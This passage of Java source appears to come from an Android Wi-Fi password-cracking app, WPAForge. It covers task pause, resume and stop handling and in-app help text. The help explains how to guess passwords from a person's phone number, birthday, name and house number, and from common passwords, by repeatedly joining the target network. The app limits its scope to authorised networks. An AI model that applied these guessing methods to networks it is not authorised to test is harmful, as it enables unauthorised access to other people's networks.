    private io.github.wlmosv_png.wpaforge.audit.HistStore.Summary histSummary() {
        long now = System.currentTimeMillis();
        if (histSummary == null || now - histSummaryAt > 30_000L) {
            histSummary = io.github.wlmosv_png.wpaforge.audit.HistStore.summary(this);
            histSummaryAt = now;
        }
        return histSummary;
    }

    /** 本机命中最多的字典（形如 {@code 01 内置弱口令常用（57 次）}）；样本不足返回空串 */
    private String topHitDictName() {
        io.github.wlmosv_png.wpaforge.audit.HistStore.Summary s = histSummary();
        if (s.topDict.isEmpty()) return "";
        return s.topDict + L.s("（" + s.topDictHits + " 次）", " (" + s.topDictHits + " hits)");
    }

    /** 本机真实战绩：跑过多少次、命中多少次 —— 比任何安慰话都有说服力 */
    private String localTrackRecord() {
        try {
            io.github.wlmosv_png.wpaforge.audit.HistStore.Summary s = histSummary();
            if (s.runs == 0) return "";
            return L.s("本机记录：跑过 " + s.runs + " 次，命中 " + s.hits + " 次"
                            + (s.hits > 0 ? " —— 工具是能中的，只是这次方向不对。" : "。"),
                    "On this device: " + s.runs + " runs, " + s.hits + " hits.");
        } catch (Throwable t) {
            return "";
        }
    }

    private static String fmtDuration(long ms) {
        if (ms <= 0) return "—";
        long sec = ms / 1000;
        if (sec < 60) return L.s(sec + " 秒", sec + "s");
        if (sec < 3600) return L.s((sec / 60) + " 分 " + (sec % 60) + " 秒",
                (sec / 60) + "m " + (sec % 60) + "s");
        return L.s((sec / 3600) + " 小时 " + ((sec % 3600) / 60) + " 分",
                (sec / 3600) + "h " + ((sec % 3600) / 60) + "m");
    }

    /**
     * 破解原理说明（「?」入口）。
     *
     * <p>七节，按"从是什么到为什么"排：
     *   ① 它在干什么 ② 为什么不用大字典 ③ 候选从哪来（含社会工程学判断基准）
     *   ④ 判断依据（判定链） ⑤ 没中是怎么回事（+本机真实数字）
     *   ⑥ 现实里会让它失效的三件事 ⑦ 边界
     *
     * <p>末尾两个跳转直接接上已有能力（填线索 / 选字典），形成闭环。
     */
    private void showCrackHelp() {
        StringBuilder b = new StringBuilder();

        b.append(L.s("① 它在干什么\n"
                        + "把\"人可能设的密码\"按可能性从高到低，一条一条真的去连一次。\n"
                        + "连上了，那条就是对的。\n\n",
                "1) What it does\nRanks likely passwords and really tries them, one by one. "
                        + "If the join succeeds, that one is right.\n\n"));

        b.append(L.s("② 为什么不翻几十万条大字典\n"
                        + "Android 一次只能连一个网络，每条要 2~4 秒。10 万条按 3 秒算 ≈ 83 小时。\n"
                        + "所以关键不是\"字典多大\"，而是最可能的那几十条有没有排在最前面。\n\n",
                "2) Why not a 100k-entry list\nAndroid can only be on one network at a time, "
                        + "2\u20134s per try. 100k entries \u2248 83 hours.\n"
                        + "So it is not about list size \u2014 it is about putting the most likely "
                        + "few dozen first.\n\n"));

        b.append(L.s("③ 候选从哪来（三层）\n"
                        + "· 你填的线索（最准）：手机号 / 生日 / 姓名拼音 / 门牌\n"
                        + "  —— 这些不在任何字典里，只有你知道\n"
                        + "· 中文高频：5201314、woaini520、zhangwei123\n"
                        + "· 通用短表：12345678、88888888、admin123 —— 跨设备命中率最高\n\n"
                        + "为什么一个手机号只出 3 种形态？\n"
                        + "人对密码的改动极小：一个手机号通常只会写成 全号 / 后 8 位 / 前面加个 1。"
                        + "主流工具（CUPP、hashcat 规则集）也只做这几种。\n"
                        + "把它来回变形——截中间几位、补个零、尾号重复——只会造出没人用过的串，"
                        + "白占一次尝试。\n"
                        + "所以派生的准则是：值少但准（每个线索最多 3 条），靠"
                        + "维度之间互拼扩展（zhangwei + 门牌 → zhangwei802），"
                        + "而不是对单个值反复变形。\n\n",
                "3) Where candidates come from\n"
                        + "\u00b7 Your hints (most accurate): phone / birthday / pinyin / house no.\n"
                        + "  These are in no wordlist \u2014 only you know them.\n"
                        + "\u00b7 Chinese high-frequency: 5201314, woaini520, zhangwei123\n"
                        + "\u00b7 Common short list: 12345678, 88888888, admin123\n\n"
                        + "Why only 3 forms per phone number?\n"
                        + "People modify passwords very little. A phone number is usually "
                        + "typed as-is, its last 8 digits, or with a leading 1. Established tools "
                        + "do the same.\n"
                        + "Reshaping it (slicing the middle, padding zeros, repeating the tail) "
                        + "only produces strings nobody ever used.\n"
                        + "So the rule is: few but right, expanded by combining facts "
                        + "(name + house no.), not by mangling one value.\n\n"));

        b.append(L.s("④ 判断依据（本项目最讲究的地方）\n"
                        + "\"看起来连上了\" ≠ \"这条密码对\"。回连旧网、缓存凭据、旧配置，"
                        + "都能让状态显示 COMPLETED。\n"
                        + "所以只认一种证据：SSID 逐字相等 + supplicant COMPLETED + 拿到有效 IP，"
                        + "三条必须来自同一行状态。\n"
                        + "宁可报\"不确定\"，也不报\"成功\"。\n\n",
                "4) How success is decided (the strict part)\n"
                        + "\"It looks connected\" \u2260 \"this password is right\". Reconnecting to "
                        + "an old network, cached credentials or stale config can all show COMPLETED.\n"
                        + "So only one piece of evidence counts: SSID exact match + supplicant "
                        + "COMPLETED + a valid IP, all three from the same status line.\n"
                        + "It would rather say \"unknown\" than claim a false success.\n\n"));

        StringBuilder miss = new StringBuilder();
        miss.append(L.s("⑤ 没中是怎么回事\n"
                        + "· 没中是常态，不是故障\n"
                        + "· 三种没中要分开：这本里确实没有 / 有 N 条没结论（不算排除）/ 没跑完\n"
                        + "· 试过的会被记住（按网络分开），换字典不会重复跑\n",
                "5) What \"no match\" means\n"
                        + "\u00b7 No match is the normal outcome, not a failure\n"
                        + "\u00b7 Three kinds: truly not in this list / N inconclusive "
                        + "(not ruled out) / not finished\n"
                        + "\u00b7 Tried candidates are remembered per network, so switching "
                        + "lists does not re-run them\n"));
        String rec = localTrackRecord();
        if (!rec.isEmpty()) miss.append(L.s("\n本机记录：", "\nOn this device: ")).append(rec);
        String top = topHitDictName();
        if (!top.isEmpty()) {
            miss.append(L.s("\n本机命中最多的是「" + top + "」—— 换这本通常更划算",
                    "\nMost hits here came from \"" + top + "\""));
        }
        b.append(miss).append("\n\n");

        b.append(L.s("⑥ 现实里会让它失效的三件事\n"
                        + "· 目标开了 WPA3 / PMF：靠\"猜密码去连\"打不动，会一直失败\n"
                        + "· 密码不在候选集合里：跑完也没中 → 补线索，或换更大的字典\n"
                        + "· 信号弱 / 距离远：会出现大量\"没结论\"——不是密码错，是没拿到证据\n\n",
                "6) Three real-world blockers\n"
                        + "\u00b7 Target uses WPA3 / PMF: guessing by connecting will just fail\n"
                        + "\u00b7 The password is not in the candidate set: add hints or use "
                        + "a bigger list\n"
                        + "\u00b7 Weak signal / far away: lots of \"inconclusive\" results \u2014 "
                        + "not a wrong password, just no evidence\n\n"));

        b.append(L.s("⑦ 边界\n只用于你自己拥有或已获授权的网络。对别人的网就是违法。",
                "7) Scope\nFor networks you own or are explicitly authorised to test only."));

        io.github.wlmosv_png.wpaforge.ui.NetDialog d =
                new io.github.wlmosv_png.wpaforge.ui.NetDialog(this,
                        L.s("这是怎么破解的？", "How does this work?"), b.toString());
        d.addItem(L.s("去填线索（提高命中率）", "Add hints (raises hit rate)"),
                dd -> showSeedDialog());
        d.addItem(L.s("怎么选字典", "Which wordlist to pick"), dd -> showDictSource());
        d.setPositive(L.s("知道了", "Got it"), null);
        d.show();
    }

    /** 一条淡分隔线，用于把顶部状态卡里的几行分开 */
    private View divider() {
        View v = new View(this);
        LinearLayout.LayoutParams lp = new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, Math.max(1, px(0.6f)));
        lp.topMargin = px(9);
        lp.bottomMargin = px(1);
        v.setLayoutParams(lp);
        v.setBackgroundColor(AmberTheme.HAIRLINE);
        return v;
    }

    /** 底部操作按钮（默认白字） */
    private Button primaryAction(String label, int bg) {
        return primaryAction(label, bg, Color.WHITE);
    }

    /** 底部操作按钮：可指定文字色（琥珀底必须用深色，白字对比度不够） */
    /**
     * 底部操作按钮（1.9.68 统一规格）。
     *
     * <p>三个按钮**同高（46dp）、同圆角、同字号、同基线**，只有底色与文字色不同。
     * 高度写死在 LayoutParams 里而不是靠 padding 撑 —— padding 会随字体缩放变化，
     * 导致「开始」比「暂停」高一截。禁用时用 {@link #setActionEnabled} 保持可读灰。
     */
    private Button primaryAction(String label, int bg, int fg) {
        Button b = new Button(this);
        b.setText(label);
        b.setAllCaps(false);
        b.setTextSize(AmberTheme.FS_STATE);
        b.setTextColor(fg);
        b.setTypeface(Typeface.create("sans-serif-medium", Typeface.NORMAL));
        b.setMinWidth(0); b.setMinimumWidth(0);
        b.setMinHeight(0); b.setMinimumHeight(0);
        b.setStateListAnimator(null);
        b.setGravity(Gravity.CENTER);
        b.setPadding(px(10), 0, px(10), 0);
        // 1.9.68：Button 默认带 font padding 与 48dp minHeight，
        // 会导致「开始破解」比另两个高半截。这里全部压平，高度只由 LayoutParams 决定。
        b.setIncludeFontPadding(false);
        b.setMinHeight(0);
        b.setMinimumHeight(0);
        b.setMinimumWidth(0);
        b.setBackground(roundBg(bg, AmberTheme.RADIUS_CHIP));
        return b;
    }

    /** 统一按钮高度（46dp）；weight 决定横向占比。 */
    private LinearLayout.LayoutParams actParamsV(int rightMargin, float weight) {
        LinearLayout.LayoutParams lp = new LinearLayout.LayoutParams(
                0, Math.round(46 * dp), weight);
        lp.rightMargin = px(rightMargin);
        return lp;
    }

    /**
     * 按钮启用态（1.9.68）：禁用时只压暗底色、**文字保持可读**。
     *
     * <p>系统默认的 disabled alpha 会把文字压到几乎看不见，
     * 用户分不清「不能用」和「文字没了」。
     */
    private void setActionEnabled(Button b, boolean enabled, int fg) {
        if (b == null) return;
        b.setEnabled(enabled);
        b.setAlpha(1f);
        b.setTextColor(enabled ? fg : AmberTheme.TEXT_DIM);
    }

    private LinearLayout.LayoutParams actParams(int rightMargin, float weight) {
        LinearLayout.LayoutParams lp = new LinearLayout.LayoutParams(
                0, ViewGroup.LayoutParams.WRAP_CONTENT, weight);
        lp.rightMargin = px(rightMargin);
        return lp;
    }

    /**
     * 把当前内存里的候选写成一个真实文件，返回路径。
     *
     * 目录用 DictStore.defaultDir（跟字典管理页同一个），文件名固定，
     * 下次生成会覆盖 —— 不会堆一堆临时文件。
     */
    private String persistGeneratedDict() {
        if (currentDict == null || currentDict.isEmpty()) return "";
        File dir = io.github.wlmosv_png.wpaforge.audit.DictStore.defaultDir(this);
        if (dir == null) return "";
        if (!dir.exists() && !dir.mkdirs()) return "";
        // 规范名走 DerivedDicts：历史上有过 `00 内置生成器.txt` 这第二个名字，
        // 结果目录里长期躺着两份同样的内容
        String genName = io.github.wlmosv_png.wpaforge.audit.DerivedDicts.generatorName();
        purgeSameGroup(dir, genName + ".txt");
        File out = new File(dir, genName + ".txt");
        try (java.io.BufferedWriter w = new java.io.BufferedWriter(
                new java.io.OutputStreamWriter(new java.io.FileOutputStream(out), "UTF-8"))) {
            for (Candidate c : currentDict) {
                w.write(c.password);
                w.write("\n");
            }
        } catch (Exception e) {
            android.util.Log.w("WPAForge", "persistGeneratedDict 失败: " + e);
            return "";
        }
        appendStream(L.s("内置字典已落地: ", "Generated dictionary saved: ")
                + out.getAbsolutePath() + "（" + currentDict.size() + L.s(" 条）", " entries)"));
        return out.getAbsolutePath();
    }

    /** 暂停 / 继续 的统一入口 */
    private void onPauseResumeClicked() {
        /* 1.9.99：与顶部网络卡、resumeTask 共用同一个仲裁结果。
         *
         * 旧实现按队列顺序取「第一条 PAUSED」—— 队列里有两条不同目标的暂停任务时，
         * 点「继续」跑哪个纯看谁先入队，而顶部显示的可能是另一个网络
         * （真机 2026-12-20：显示 6A:93，继续跑 92:93）。
         */
        final io.github.wlmosv_png.wpaforge.audit.ResumeTargetArbiter.Pick pk =
                io.github.wlmosv_png.wpaforge.audit.ResumeTargetArbiter.pick(
                        new java.util.ArrayList<>(queueCache),
                        targetState == null ? "" : targetState.key,
                        userPickedTargetThisSession);
        TaskQueue.Task pausedTask = null, runningTask = null;
        if (pk.task != null) {
            if (pk.task.state == TaskQueue.State.RUNNING) runningTask = pk.task;
            else if (pk.task.state == TaskQueue.State.PAUSED) pausedTask = pk.task;
        }
        /* 诊断埋点（1.9.99）：把「为什么选了这条」写进 logcat。
         * 真机上出现「显示一个网络、继续跑另一个」时，这是唯一能还原现场的证据。 */
        android.util.Log.i("WPAForgeUI", "resume-pick reason=" + pk.reason
                + " task=" + (pk.task == null ? "null"
                        : (pk.task.state + "/" + pk.task.bssid + "/" + pk.task.dictName))
                + " targetKey=" + (targetState == null ? "-" : targetState.key)
                + " prefsKey=" + io.github.wlmosv_png.wpaforge.Prefs.targetKey(this)
                + " queue=" + queueCache.size());
        if (pausedTask != null && runningTask == null) {
            resumeTask(pausedTask);
            appendStreamColored(L.s("▶ 恢复执行…", "▶ Resuming…"), OK_GREEN);
        } else if (runningTask != null) {
            CrackService svc = liveService();
            if (svc != null) svc.pause();
            appendStreamColored(L.s("‖ 正在暂停…（进度保留）",
                    "‖ Pausing… (progress kept)"), ACCENT);
            refreshQueue();
        } else {
            Toast.makeText(this, L.s("当前没有正在跑的任务", "No task is running"),
                    Toast.LENGTH_SHORT).show();
        }
    }

    /** 停止的统一入口 */
    private void onStopClicked() {
        boolean active = false;
        for (TaskQueue.Task t : queueCache) {
            if (t.state == TaskQueue.State.RUNNING
                    || t.state == TaskQueue.State.PENDING
                    || t.state == TaskQueue.State.PAUSED) { active = true; break; }
        }
        if (!active) {
            Toast.makeText(this, L.s("当前没有正在跑的任务", "No task is running"),
                    Toast.LENGTH_SHORT).show();
            return;
        }
        // **先改队列**，再通知服务。顺序很重要：
        // 队列是 UI 的唯一真相，先改这里，用户点完立刻能看到状态变化，
        // 不会出现「点了没反应，过几秒才停」的观感。
        for (TaskQueue.Task t : queueCache) {
            if (t.state == TaskQueue.State.RUNNING
                    || t.state == TaskQueue.State.PENDING
                    || t.state == TaskQueue.State.PAUSED) {
                t.state = TaskQueue.State.STOPPED;
                TaskQueue.update(this, t);
            }
        }
        // 再让工作线程退出当前那条。
        // 它会阻塞到当前候选等完（每条最多几秒），
        // 但队列状态已经是停止，界面不会再显示"进行中"。
        CrackService svc = liveService();
        if (svc != null) {
            svc.stopAll();
        }
        CrackService st = CrackService.get();
        if (st != null && st != svc) st.stopAll();
        appendStreamColored(L.s("■ 正在中止…", "■ Stopping…"), DANGER);
        refreshQueue();
    }

    /**
     * 从「权威」重建 目标 / 字典 的**显示状态**（2026-10-24 反馈修复）。
     *
     * <h3>原来的问题</h3>
     * 目标与字典只存在 Activity 的内存字段里。系统在后台把 Activity 回收、
     * 用户再回来（或暂停后继续）时，Activity 是新建的：字段为空 →
     * 顶上两张卡显示「未选择目标 / 未选择字典」，而服务其实正拿着它们跑。
     * 这是**显示没有单一权威**的典型症状：真实的权威（服务 + 持久化队列）
     * 一直好好的，只有界面自己忘了。
     *
     * <h3>现在的做法（权威 + 派生显示）</h3>
     * <ol>
     *   <li><b>目标</b>：内存里没有 → 取「服务正在跑的任务」，再退到「队列里第一个
     *       RUNNING/PAUSED 任务」，用 {@code task.toNetRecord()} 还原；</li>
     *   <li><b>字典</b>：优先直接用**服务正在使用的**那份候选列表（与引擎同源，
     *       零成本）；服务不在或没在跑，就用任务里的 {@code dictName/dictSize}
     *       先把名字与条数显示出来，同时**后台**按 {@code dictPath} 读盘补齐列表
     *       （列表还要给「开始」用，所以必须补，但不该卡住界面）；</li>
     *   <li><b>只在缺失时才覆盖</b>：用户本次已经选好的目标/字典绝不被动过 ——
     *       否则「我明明选了别的」会被运行中的任务顶掉。</li>
     * </ol>
     * 本方法是幂等的，可以在绑定服务、队列变化、回前台、切回本页时重复调用。
     */
    private void restoreSelectionFromAuthority() {
        /* ⓪ 目标恢复（1.9.99 重排，P0 真机事故）。
         *
         * 旧顺序是「先用 Prefs 的上次记忆填 targetNet，再用活动任务升级」——
         * 而上一步一旦填了 targetNet，下一步的判据（targetNet == null）就恒假，
         * 于是活动任务的 BOUND（最高权威）被历史值彻底挡住。
         *
         * 真机症状（2026-12-20，1.9.98）：队列首条是 92:93:7D:45:DC:EF 的
         * 暂停计划任务，破解页顶部却显示「上次: 2.4G-3 · 6A:93:7D:41:CC:3B（未确认）」，
         * 点「继续」实际跑的是 92:93 —— 显示与执行各说各的。
         *
         * 现在：先问 ResumeTargetArbiter「该显示 / 该继续的是哪条任务」，
         * 有活动任务需要绑定时立刻 BOUND；只有真的没有活动任务，才回落 Prefs 记忆
         * （仍是 REMEMBERED，文案照旧标「上次…（未确认）」）。
         */
        final io.github.wlmosv_png.wpaforge.audit.ResumeTargetArbiter.Pick pk =
                io.github.wlmosv_png.wpaforge.audit.ResumeTargetArbiter.pick(
                        new java.util.ArrayList<>(queueCache),
                        targetState == null ? "" : targetState.key,
                        userPickedTargetThisSession);
        boolean boundToTask = false;
        android.util.Log.i("WPAForgeUI", "restore-pick reason=" + pk.reason
                + " task=" + (pk.task == null ? "null"
                        : (pk.task.state + "/" + pk.task.bssid))
                + " targetKey=" + (targetState == null ? "-" : targetState.key)
                + " queue=" + queueCache.size());
        if (pk.task != null && pk.task.ssid != null && !pk.task.ssid.isEmpty()) {
            try {
                final io.github.wlmosv_png.wpaforge.core.NetRecord tn = pk.task.toNetRecord();
                final String nowKey = io.github.wlmosv_png.wpaforge.audit.TriedSet
                        .targetKey(tn.bssid, tn.ssid);
                final boolean same = targetState != null && nowKey.equals(targetState.key);
                if (pk.binding && (!same || targetState.validity
                        != io.github.wlmosv_png.wpaforge.audit.TargetState.Validity.BOUND)) {
                    targetNet = tn;
                    targetState = io.github.wlmosv_png.wpaforge.audit.TargetState
                            .bindTask(this, tn);
                    updateTargetLabel();
                    refreshSkippedForCurrentDict();
                }
                boundToTask = true;
            } catch (Throwable ignored) {}
        }
        // ① 没有活动任务时，才用持久化的「上次记忆」兜底（REMEMBERED）。
        if (!boundToTask && (targetState == null || targetState.validity
                == io.github.wlmosv_png.wpaforge.audit.TargetState.Validity.NONE)) {
            io.github.wlmosv_png.wpaforge.audit.TargetState remembered =
                    io.github.wlmosv_png.wpaforge.audit.TargetState.load(this);
            if (remembered.validity
                    != io.github.wlmosv_png.wpaforge.audit.TargetState.Validity.NONE) {
                targetState = remembered;
                if (targetNet == null && remembered.net != null) targetNet = remembered.net;
                updateTargetLabel();
            }
        }

        /* ①¼ 先找回「这个目标启用的是哪种执行方式」（1.9.113）。
         *
         * 必须在**目标恢复之后**：启用标志按 targetKey 存，
         * 而 currentTargetKey() 在目标还没恢复时算出来的是另一个键 ——
         * 放在函数最开头会读不到自己刚写的那一条（第一版就是这么错的）。
         *
         * 顺序：目标 → 执行方式 → 队列里的活计划（①½ 会在真有活动任务时覆盖，
         * 那是对的：正在跑的计划本来就该是计划模式）。 */
        restorePlanModeFlag();

        // ①½ 计划模式恢复：进程被杀/重进页面后，若服务端正在跑多字典计划
        // （planForDisplay 非空且未终态），把界面切回计划模式，别让用户误以为还是单本。
        //
        // P0：终态计划（已命中/全部跑完/已停止）**不再抢占**模式与字典通道 ——
        // 否则用户永远回不到普通单字典选择。终态只做提示，由用户显式清理或重选。
        if (!usePlanMode) {
            /* 1.9.99：补一条**不依赖服务实例**的判据。
             *
             * 旧实现只看 {@code liveService().planForDisplay()}。进程被回收、
             * 或用户 force-stop 后重开时服务是死的 → 恒 null → 界面把计划任务
             * 当单字典渲染。真机同屏矛盾：
             *   「已暂停 · 06 通用密码数据集 11/4800」
             *   「当前字典: 未选择 · 4800 条」
             * 而计划行、整体进度整块消失 —— 用户看不出这是多字典计划。
             *
             * 现在：队列里有 fromPlan 的活动任务、且该目标的计划文件存在且非终态，
             * 就判定为计划模式。终态仍不抢占（既有 P0 约定不变）。
             */
            CrackService svc0 = liveService();
            io.github.wlmosv_png.wpaforge.audit.DictPlan livePlan =
                    svc0 == null ? null : svc0.planForDisplay();
            if (livePlan == null && pk.task != null && pk.task.fromPlan) {
                io.github.wlmosv_png.wpaforge.audit.DictPlan onDisk =
                        io.github.wlmosv_png.wpaforge.audit.DictPlan.load(
                                io.github.wlmosv_png.wpaforge.audit.DictPlan.fileFor(
                                        this, io.github.wlmosv_png.wpaforge.audit.TriedSet
                                                .targetKey(pk.task.bssid, pk.task.ssid)));
                if (!onDisk.items.isEmpty() && !onDisk.state.isTerminal()) {
                    livePlan = onDisk;
                }
            }
            if (livePlan != null && !livePlan.items.isEmpty() && !livePlan.state.isTerminal()) {
                setPlanModeFlag(true);
                selectedPlan = livePlan;
                updateDictStatus();
                updateConnectDict();
            }
        }

        // ② 字典
        if ((currentDict == null || currentDict.isEmpty()) && !dictReloading) {
            CrackService svc = liveService();
            java.util.List<Candidate> engineDict = svc == null ? null : svc.dictForDisplay();
            if (engineDict != null && !engineDict.isEmpty()) {
                // 与引擎同一份：直接采用（这就是权威）
                currentDict = engineDict;
                dictSizeShown = engineDict.size();
                TaskQueue.Task t = svc.current();
                if (t != null) {
                    if (currentDictName == null || currentDictName.isEmpty()) {
                        currentDictName = t.dictName == null ? "" : t.dictName;
                    }
                    if (currentDictPath == null || currentDictPath.isEmpty()) {
                        currentDictPath = t.dictPath == null ? "" : t.dictPath;
                    }
                    /* 快照校验（2026-12-05，P1-4）。
                     *
                     * 这条路径绕过 applyDict 直接从引擎恢复（服务是权威），
                     * 但它**没有校验磁盘文件是否已被改动**：
                     * 服务说「当前字典是 A、N 条」，而磁盘上的 A 可能已被
                     * 用户编辑过 —— 此时 UI 显示旧条数，实际跑新内容。
                     *
                     * 现在补一道只读校验：文件存在且哈希与快照一致才认为可信；
                     * 不一致时**不改动状态**，只记一条说明（不弹窗打断），
                     * 因为服务仍在跑，贸然清空反而更糟。 */
                    final String chkPath = currentDictPath;
                    final io.github.wlmosv_png.wpaforge.audit.DictSnapshot saved =
                            io.github.wlmosv_png.wpaforge.DictSnapshotStore.load(this);
                    if (chkPath != null && !chkPath.isEmpty() && saved.present()
                            && chkPath.equals(saved.filePath)
                            && !saved.fileSha256.isEmpty()) {
                        final String wantHash = saved.fileSha256;
                        new Thread(() -> {
                            String nowHash = io.github.wlmosv_png.wpaforge.audit.DictSnapshot
                                    .sha256OfFile(chkPath);
                            if (!wantHash.equals(nowHash)) {
                                ui.post(() -> appendStream(L.s(
                                        "提示：当前字典文件已被外部改动，界面条数可能与实际内容不一致。"
                                                + "建议重新选择或重新派生一本。",
                                        "Note: the current dictionary file changed on disk; "
                                                + "the entry count shown may not match its "
                                                + "actual content. Re-pick or re-derive it.")));
                            }
                        }, "dict-restore-verify").start();
                    }
                }
                // 权威重建之后必须把工作台一起带上，否则会出现
                // 「破解页有字典、审计页说没有」这种前后不一致。
                syncWorkbenchDict();
            } else {
                TaskQueue.Task t = activeTaskForDisplay();
                if (t != null) {
                    if (currentDictName == null || currentDictName.isEmpty()) {
                        currentDictName = t.dictName == null ? "" : t.dictName;
                    }
                    if (currentDictPath == null || currentDictPath.isEmpty()) {
                        currentDictPath = t.dictPath == null ? "" : t.dictPath;
                    }
                    if (t.dictSize > 0) dictSizeShown = t.dictSize;

                    final String path = currentDictPath;
                    final String name = currentDictName;
                    if (path != null && !path.isEmpty()) {
                        dictReloading = true;
                        new Thread(() -> {
                            java.util.List<Candidate> reloaded = null;
                            try {
                                reloaded = io.github.wlmosv_png.wpaforge.audit.DictStore.load(
                                        new java.io.File(path), 0);
                            } catch (Throwable ignored) {}
                            final java.util.List<Candidate> r = reloaded;
                            ui.post(() -> {
                                dictReloading = false;
                                if (r != null && !r.isEmpty()
                                        && (currentDict == null || currentDict.isEmpty())) {
                                    currentDict = r;
                                    dictSizeShown = r.size();
                                    currentDictName = name;
                                    syncWorkbenchDict();
                                }
                                updateConnectDict();
                                updateDictStatus();
                            });
                        }, "wpaforge-dict-reload").start();
                    }
                }
            }
        }

        updateTargetLabel();
        updateConnectDict();
        updateConnectMode();
        updateDictStatus();
    }

    /**
     * 本目标的**活动任务**（RUNNING 优先，其次 PAUSED）。
     *
     * <p>与 {@link #liveQueueTask()} 的区别：那个不看目标，队列里只要有一条
     * 别的网络在暂停，它就会返回那一条 —— 显示与「继续」都可能指到别的网络上
     * （1.9.99 真机：顶部 6A:93、继续跑 92:93）。
     *
     * <p>本方法是「换跑法」判断的输入：只有**同一个目标**上还有活动任务，
     * 才需要交接；别的目标的待办不归这次操作管。
     */
    private TaskQueue.Task liveQueueTaskForTarget(String key) {
        if (key == null || key.isEmpty()) return null;
        TaskQueue.Task paused = null;
        for (TaskQueue.Task t : queueCache) {
            if (t == null || !TaskQueue.isLive(t.state)) continue;
            if (!key.equals(io.github.wlmosv_png.wpaforge.audit.TriedSet
                    .targetKey(t.bssid, t.ssid))) continue;
            if (t.state == TaskQueue.State.RUNNING) return t;
            if (paused == null) paused = t;
        }
        return paused;
    }

    /** 本目标的执行方式：计划 / 单字典 / 未定。 */
    private static final String RUN_PLAN = "PLAN";
    private static final String RUN_SINGLE = "SINGLE";
    private static final String RUN_NONE = "NONE";

    /**
     * **现在实际在跑什么** —— 显示专用判据（1.9.114）。
     *
     * <h3>为什么要和 {@link #planModeActive()} 分开</h3>
     * 它们回答的是两个不同问题：
     * <ul>
     *   <li>{@code runningMode()}：<b>队列里那条活任务</b>是什么跑法 —— 由此决定
     *       字典卡显示什么、「继续」会跑什么；</li>
     *   <li>{@code planModeActive()}：<b>下次点开始</b>该走哪条分支 —— 由用户的选择
     *       （{@code usePlanMode}）与计划是否终结决定。</li>
     * </ul>
     *
     * <p>把两者混成一个判据，就会出现 2026-12-20 那一串事故：
     * 显示说单字典、点开始跑计划；或者计划已结束仍霸占入口。
     * 分开之后，两个问题各自有唯一答案，而「两者不一致」这种状态由
     * {@link #adoptSingleDictMode} / {@link #activatePlan} 在切换时消除 ——
     * 也就是说：**不一致不会长期存在，只在切换的那一瞬间存在**。
     */
    private String runningMode() {
        TaskQueue.Task live = liveQueueTaskForTarget(currentTargetKey());
        if (live != null) return live.fromPlan ? RUN_PLAN : RUN_SINGLE;
        if (planModeActive()) return RUN_PLAN;
        if (currentDict != null && !currentDict.isEmpty()) return RUN_SINGLE;
        return RUN_NONE;
    }

    /**
     * 显示用的「活动任务」：正在跑的优先，其次队列里第一个 RUNNING/PAUSED。
     * <p>只用于重建显示；不改队列、不改任何状态。
     */
    private TaskQueue.Task activeTaskForDisplay() {
        CrackService svc = liveService();
        if (svc != null) {
            TaskQueue.Task cur = svc.current();
            if (cur != null) return cur;
        }
        /* 1.9.99：与顶部网络卡、「继续」按钮共用同一仲裁，
         * 不再按队列顺序随手取第一条 —— 那是显示与执行分裂的源头。 */
        return io.github.wlmosv_png.wpaforge.audit.ResumeTargetArbiter.pick(
                new java.util.ArrayList<>(queueCache),
                targetState == null ? "" : targetState.key,
                userPickedTargetThisSession).task;
    }

    /** 执行方式：仅 Root，点击只弹提示 */
    /** 空状态提示 */
    private void updateEmptyHint() {
        if (connectEmptyHint == null) return;
        boolean empty = streamBuffer.length() == 0;
        // （SpannableStringBuilder 同样有 length()，无需改动语义）
        connectEmptyHint.setVisibility(empty ? View.VISIBLE : View.GONE);
        if (empty) {
            if (!streamLines.isEmpty()) {
                /* 有日志、但当前筛选把它们全挡掉了 —— 跟「没有日志」是两回事。
                 *
                 * 旧实现把文案**写死**成「已按「关键」筛选 … 点「全部」查看」，
                 * 于是真机出现死循环（2026-12-20 实测）：
                 *   ① 那 2 行其实属于 DETAIL（诊断类）；
                 *   ② 「全部」按设计**不含** DETAIL，点它页面毫无变化；
                 *   ③ 提示却继续写着「点「全部」查看」……
                 * 用户连点两次「全部」，屏幕上什么都不会发生。
                 *
                 * 现在文案由**当前筛选态**推导，永远指向真正该点的那一枚：
                 *   · 关键态 → 内容里有非关键行 → 点「全部」
                 *   · 全部态 → 剩下的都是诊断 → 点「详情」
                 *   · 详情态 → 仍为空说明一行都渲染不出来 → 直说
                 */
                connectEmptyHint.setText(filterEmptyHint(streamLines.size()));
            } else {
                boolean ready = targetNet != null && currentDict != null && !currentDict.isEmpty();
                // U2：这里**必须**看队列状态，不能只看「有没有选目标」。
                // 否则会出现「顶部：已暂停」+「日志区：准备就绪，点开始」同屏矛盾
                // （真机 2026-11-02 实测）。
                TaskQueue.State qs = currentQueueState();
                String hint;
                if (qs == TaskQueue.State.PAUSED) {
                    hint = L.s("已暂停 · 进度已保留\n点下面的「▶ 继续」接着跑",
                            "Paused · progress kept\nTap “▶ Resume” below to continue");
                } else if (qs == TaskQueue.State.PENDING) {
                    hint = L.s("正在准备…", "Preparing…");
                } else if (qs == TaskQueue.State.RUNNING) {
                    hint = L.s("正在跑，结果会出现在这里", "Running - results appear here");
                } else if (ready) {
                    hint = L.s("准备就绪\n点下面的「▶ 开始」",
                            "Ready\nTap “▶ Start” below");
                } else {
                    hint = L.s("先选目标和字典\n（点上面两行可以更换）",
                            "Pick a target and a dictionary first\n(tap the lines above to change)");
                }
                // 空状态里带一句「看原理」—— 还没跑过的人最需要它
                connectEmptyHint.setText(hint
                        + L.s("\n\n右上角「?」看它是怎么破解的",
                                "\n\nTap “?” at the top right to see how it works"));
            }
        }
    }

    /**
     * 「有日志但一行都显示不出来」时该怎么说 —— 由**当前筛选态**推导。
     *
     * <p>与 {@code LogFilter.visible(kind, keyOnly, detail)} 是同一条规则的两面：
     * 前者决定「显示什么」，这里决定「没显示时告诉用户下一步点哪」。
     * 两者必须一起改，否则就会出现「提示让人点『全部』，而『全部』不显示那些行」。
     *
     * @param total 缓冲区里的总行数（{@code streamLines.size()}）
     */
    private String filterEmptyHint(int total) {
        if (streamKeyOnly) {
            /* 关键态还藏着东西：其中可能有非关键行。
             * 判断一下「全部」态能不能多出东西，不能就直接指向「详情」。 */
            final boolean allWouldShowMore = countVisible(false, streamDetailMode) > 0;
            return allWouldShowMore
                    ? L.s("已按「关键」筛选\n共 " + total + " 行 · 点「全部」查看更多",
                          "Filtered to Key\n" + total + " lines · tap “All” for more")
